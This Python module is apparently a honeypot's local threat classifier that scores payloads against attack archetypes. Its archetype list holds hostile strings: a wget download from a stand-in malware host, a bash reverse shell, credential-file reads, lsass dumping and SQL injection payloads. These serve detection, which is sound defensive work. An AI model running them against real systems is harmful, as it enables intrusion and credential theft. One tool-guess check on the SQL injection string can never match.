"""
Local Sentinel Engine v1.0
Advanced mathematical fallback for Gemini AI.
Uses TF-IDF Vectorization and Cosine Similarity to analyze attack intent.
"""
import logging
import json
import numpy as np
from sklearn.feature_extraction.text import TfidfVectorizer
from sklearn.metrics.pairwise import cosine_similarity
from datetime import datetime

logger = logging.getLogger("local_intel")

# ── Intelligence Matrix (The 'Brain' of the Local Engine) ──────────────────────
# These archetypes represent known attack methodologies.
INTEL_ARCHETYPES = {
    "Reconnaissance": [
        "nmap -sS -sV -A", "masscan -p1-65535", "zmap", "port scan", "directory traversal",
        "whoami", "id", "uname -a", "ip addr", "netstat -ano", "systeminfo"
    ],
    "Brute Force": [
        "admin password", "root 123456", "oracle manager", "sa password", 
        "POST /login username=admin&password=password", "hydra", "medusa"
    ],
    "Exploitation": [
        "wget http://malware.com/shell.sh", "curl -O /tmp/x", "chmod +x /tmp/x",
        "bash -i >& /dev/tcp/", "nc -lvnp", "php -r 'eval(base64_decode(...))'",
        "powershell -ExecutionPolicy Bypass", "msfvenom", "meterpreter"
    ],
    "SQL Injection": [
        "' OR '1'='1", "UNION SELECT ALL", "DROP TABLE users", "SLEEP(5)",
        "AND 1=1", "INFORMATION_SCHEMA.TABLES", "sqlmap"
    ],
    "Credential Access": [
        "cat /etc/passwd", "cat /etc/shadow", "mimikatz", "procdump lsass",
        "reg save HKLM\\SAM", "authorized_keys"
    ],
    "Web Decoy Access": [
        "/wp-admin", "/phpmyadmin", "/.env", "/config.php", "/robots.txt",
        "GET /manager/html", "POST /xmlrpc.php"
    ]
}

class LocalSentinelEngine:
    def __init__(self):
        self._vectorizer = TfidfVectorizer(token_pattern=r"(?u)\b\w\w+\b|[^\w\s]")
        self._archetype_vectors = {}
        self._fit_archetypes()

    def _fit_archetypes(self):
        """Prepare the vector space based on known archetypes."""
        all_samples = []
        labels = []
        for archetype, samples in INTEL_ARCHETYPES.items():
            all_samples.extend(samples)
            labels.extend([archetype] * len(samples))
        
        # Train on the archetype samples
        self._vectorizer.fit(all_samples)
        
        # Pre-calculate mean vectors for each archetype
        for archetype in INTEL_ARCHETYPES.keys():
            samples = INTEL_ARCHETYPES[archetype]
            vectors = self._vectorizer.transform(samples)
            self._archetype_vectors[archetype] = np.mean(vectors.toarray(), axis=0).reshape(1, -1)

    def analyze(self, payload: str, protocol: str) -> dict:
        """Perform semantic analysis via vector similarity."""
        if not payload:
            return self._default_fallback(protocol)

        payload_vec = self._vectorizer.transform([payload]).toarray()
        
        similarities = {}
        for archetype, arch_vec in self._archetype_vectors.items():
            sim = cosine_similarity(payload_vec, arch_vec)[0][0]
            similarities[archetype] = float(sim)

        # Find best match
        best_intent = max(similarities, key=similarities.get)
        confidence = similarities[best_intent]
        
        # Adjust confidence based on protocol relevance
        if protocol == "HTTP_ERP" and best_intent == "Web Decoy Access":
            confidence = min(1.0, confidence + 0.2)
        
        # Determine Threat Level
        threat_level = "LOW"
        if confidence > 0.4:
            if best_intent in ["Exploitation", "SQL Injection", "Credential Access"]:
                threat_level = "HIGH"
            else:
                threat_level = "MEDIUM"
        if confidence > 0.7 and threat_level == "HIGH":
            threat_level = "CRITICAL"

        # Construct Narrative Intelligence
        summary = self._build_narrative(best_intent, confidence, protocol, payload)
        
        return {
            "intent": best_intent,
            "summary": summary,
            "confidence": round(confidence, 2),
            "threat_level": threat_level,
            "tool_guess": self._guess_tool(payload),
            "actor_type": self._classify_actor(best_intent, confidence),
            "recommendations": self._get_recommendations(best_intent, threat_level),
            "source": "local_sentinel"
        }

    def _build_narrative(self, intent, conf, proto, payload):
        """Builds a human-like reasoning narrative."""
        intensity = "highly targeted" if conf > 0.6 else "automated-style"
        p_desc = f"via the {proto} service"
        
        narrative = (
            f"The Sentinel engine detected a {intensity} {intent} attempt {p_desc}. "
            f"The attack signature shows a {int(conf*100)}% semantic match with known "
            f"{intent.lower()} methodologies. "
        )
        
        if intent == "Exploitation":
            narrative += "The attacker is attempting to escalate privileges or download malicious artifacts."
        elif intent == "Brute Force":
            narrative += "Pattern analysis suggests a credential stuffing or dictionary-based authentication bypass."
        elif intent == "Reconnaissance":
            narrative += "This activity is consistent with infrastructure mapping and service discovery."
        else:
            narrative += "Activity suggests an active search for vulnerabilities or misconfigurations."
            
        return narrative

    def _guess_tool(self, payload):
        p = payload.lower()
        if "nmap" in p: return "Nmap"
        if "sqlmap" in p: return "sqlmap"
        if "wget" in p or "curl" in p: return "Web Downloader (sh/wget)"
        if "mimikatz" in p: return "Mimikatz"
        if "' OR '1'='1" in p: return "Manual SQLi"
        return "Unknown Scanner"

    def _classify_actor(self, intent, conf):
        if conf > 0.8: return "Targeted Attacker"
        if intent == "Reconnaissance": return "Automated Botnet"
        if intent == "Web Decoy Access": return "Web Scanner / Crawler"
        return "Script Kiddie"

    def _get_recommendations(self, intent, threat):
        recs = ["Monitor IP for repeat activity", "Verify service isolation"]
        if threat in ["HIGH", "CRITICAL"]:
            recs.insert(0, "IMMEDIATE: Block IP at perimeter")
        if intent == "Brute Force":
            recs.append("Trigger account lockout / rotate credentials")
        return recs

    def _default_fallback(self, protocol):
        return {
            "intent": "Connection Probe",
            "summary": f"A connection was established on {protocol} but no payload was sent.",
            "confidence": 0.5,
            "threat_level": "LOW",
            "source": "local_sentinel"
        }

# Singleton
local_sentinel = LocalSentinelEngine()
